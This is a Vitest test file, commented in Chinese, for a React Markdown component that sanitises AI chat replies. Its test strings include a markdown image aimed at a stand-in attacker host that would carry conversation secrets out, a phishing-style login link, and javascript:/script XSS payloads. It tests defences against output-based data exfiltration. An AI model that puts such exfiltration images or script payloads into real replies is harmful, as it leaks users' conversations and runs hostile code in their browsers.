import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import Markdown, { isInternalHref } from "./Markdown";

function render(markdown, props = null) {
  return renderToStaticMarkup(React.createElement(Markdown, props, markdown));
}

describe("AI 回覆的輸出防護", () => {
  it("不渲染圖片：外站圖片網址會被拿來偷帶對話內容", () => {
    const html = render("看這裡 ![x](https://evil.example/leak?q=secret)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });

  it("外部連結只顯示文字與網址，不能點", () => {
    const html = render("[登入驗證](https://evil.example/login)");
    expect(html).not.toContain("<a");
    expect(html).toContain("登入驗證");
    expect(html).toContain("(https://evil.example/login)");
  });

  it("站內路徑照常可以點", () => {
    const html = render("到[我的資源](/my-resources)看看");
    expect(html).toContain('<a href="/my-resources">我的資源</a>');
  });

  it("javascript: 與原始 HTML 不會變成可執行的內容", () => {
    const html = render('[點我](javascript:alert(1)) <script>alert(1)</script>');
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("<script");
  });

  it("協定相對網址算外站", () => {
    expect(isInternalHref("//evil.example")).toBe(false);
    expect(isInternalHref("/jobs")).toBe(true);
    expect(isInternalHref("https://skylab.example/jobs")).toBe(false);
  });
});

describe("共用 Markdown 的排版與 trusted", () => {
  it("清單照常輸出 ul／ol（符號由樣式補回）", () => {
    const html = render("- 甲\n- 乙\n\n1. 第一步\n2. 第二步");
    expect(html).toContain("<ul>");
    expect(html).toContain("<ol>");
    expect(html).toContain("<li>第二步</li>");
  });

  it("trusted（使用者自己的模型）：外部連結可點並開新分頁，圖片照常顯示", () => {
    const html = render("[文件](https://docs.example/a) ![圖](https://img.example/a.png)", { trusted: true });
    expect(html).toContain('<a href="https://docs.example/a" target="_blank" rel="noopener noreferrer">文件</a>');
    expect(html).toContain('<img src="https://img.example/a.png"');
  });

  it("trusted 也擋 javascript: 與原始 HTML", () => {
    const html = render('[點我](javascript:alert(1)) <script>alert(1)</script>', { trusted: true });
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("<script");
  });

  it("額外的元素渲染會套上，連結防護仍在", () => {
    const html = render("## 標題\n\n[外站](https://evil.example)", {
      components: { h2: ({ children }) => React.createElement("h2", { "data-custom": "yes" }, children) },
    });
    expect(html).toContain('<h2 data-custom="yes">標題</h2>');
    expect(html).not.toContain("<a");
  });
});
